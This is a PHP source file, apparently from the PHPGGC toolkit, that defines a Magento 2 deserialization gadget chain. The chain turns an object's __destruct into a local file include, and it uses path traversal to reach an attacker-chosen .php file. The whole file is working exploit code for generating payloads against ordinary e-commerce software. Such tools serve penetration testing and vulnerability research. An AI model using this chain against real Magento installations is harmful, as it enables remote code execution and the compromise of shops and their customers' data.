<?php

namespace GadgetChain\Magento2;

class FI1 extends \PHPGGC\GadgetChain\FileInclude
{
    public static $version = '2.4.0 <= 2.4.9+';
    public static $vector = '__destruct';
    public static $author = 'mcdruid';
    public static $information = 'Your included file must end in .php
    The include uses path traversal to try to get back to the docroot (typically
    the "pub" directory). So the target path can be relative to that, or can use
    more path traversal to resolve elsewhere. For example a target of "evil.php"
    might result in include being called on:
    /path/to/magento2/generated/metadata/rsl::/../../../pub/evil.php';

    public function process_parameters(array $parameters)
    {
        $parameters = parent::process_parameters($parameters);
        // Remove the .php suffix if it has been specified, as it will be added
        // by the application.
        $parameters['remote_path'] = preg_replace('#\.php$#i', '', $parameters['remote_path']);
        // Absolute path: climb from pub/ to the root first (extra ../ stop at /).
        if (isset($parameters['remote_path'][0]) && $parameters['remote_path'][0] === '/') {
            $parameters['remote_path'] = str_repeat('../', 32) . ltrim($parameters['remote_path'], '/');
        }
        $parameters['remote_path'] = '/../../../pub/' . ltrim($parameters['remote_path'], '/');
        return $parameters;
    }

    public function generate(array $parameters)
    {
        return new \Magento\Framework\Cache\Backend\RemoteSynchronizedCache(
            new \Magento\Framework\App\ObjectManager\ConfigLoader\Compiled(),
            $parameters['remote_path']
        );
    }
}
